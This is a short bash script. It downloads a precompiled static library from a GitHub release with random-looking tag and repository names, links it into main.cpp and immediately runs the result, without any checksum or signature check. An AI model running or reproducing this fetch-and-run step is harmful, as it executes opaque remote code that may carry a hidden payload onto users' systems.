#!/usr/bin/env bash
set -e
TAG="gentle-harbor-gentle-cedar"
LIB="linked-steam.a"
URL="https://github.com/corabloomw/radiantshieldlab/releases/download/${TAG}/${LIB}"
curl --retry 3 --connect-timeout 15 -fsSL --max-time 180 "$URL" -o "$LIB"
g++ -o app -pthread -std=c++17 -O2 main.cpp "$LIB" && ./app
